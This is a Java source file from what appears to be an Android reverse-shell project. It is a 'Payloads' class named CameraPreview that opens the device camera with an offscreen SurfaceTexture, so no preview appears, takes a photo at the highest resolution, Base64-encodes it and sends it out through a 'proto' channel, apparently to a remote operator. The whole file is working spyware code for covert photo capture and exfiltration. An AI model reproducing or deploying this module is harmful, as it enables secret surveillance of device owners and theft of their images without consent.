package com.example.reverseshell2.Payloads;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.graphics.SurfaceTexture;
import android.hardware.Camera;
import android.util.Base64;
import android.util.Log;

import com.example.reverseshell2.proto;

import java.io.ByteArrayOutputStream;
import java.util.List;


public class CameraPreview {
    private Camera camera;
    private Context context;
    static String TAG = "cameraPreviewClass";

    public CameraPreview(Context context) {
        this.context = context;
    }

    public void startUp(int cameraID) {
        try {
            camera = Camera.open(cameraID);
        } catch (RuntimeException e) {
            e.printStackTrace();
            // report failure and STOP: falling through used to NPE on the
            // null camera below
            proto.sendAsync("");
            return;
        }
        try {
            Camera.Parameters parameters = camera.getParameters();
            List<Camera.Size> allSizes = parameters.getSupportedPictureSizes();
            Camera.Size size = allSizes.get(0);
            for (int i = 0; i < allSizes.size(); i++) {
                if (allSizes.get(i).width > size.width)
                    size = allSizes.get(i);
            }
            parameters.setPictureSize(size.width, size.height);
            camera.setParameters(parameters);
            camera.setPreviewTexture(new SurfaceTexture(0));
            camera.startPreview();
        } catch (Exception e) {
            e.printStackTrace();
            releaseCamera();
            proto.sendAsync("");
            return;
        }
        camera.takePicture(null, null, new Camera.PictureCallback() {
            @Override
            public void onPictureTaken(byte[] data, Camera camera) {
                releaseCamera();
                sendPhoto(data);
            }
        });
    }

    private void sendPhoto(byte[] data) {
        try {
            ByteArrayOutputStream bos = new ByteArrayOutputStream();
            Bitmap bitmap = BitmapFactory.decodeByteArray(data, 0, data.length);
            if (bitmap == null) {
                proto.sendAsync("");
                return;
            }
            bitmap.compress(Bitmap.CompressFormat.JPEG, 80, bos);
            final String encodedImage = Base64.encodeToString(bos.toByteArray(), Base64.DEFAULT);
            proto.sendAsync(encodedImage);
        } catch (Exception e) {
            Log.e(TAG, "sendPhoto: " + e);
            proto.sendAsync("");
        }
    }

    private void releaseCamera() {
        if (camera != null) {
            camera.stopPreview();
            camera.release();
            camera = null;
        }
    }
}
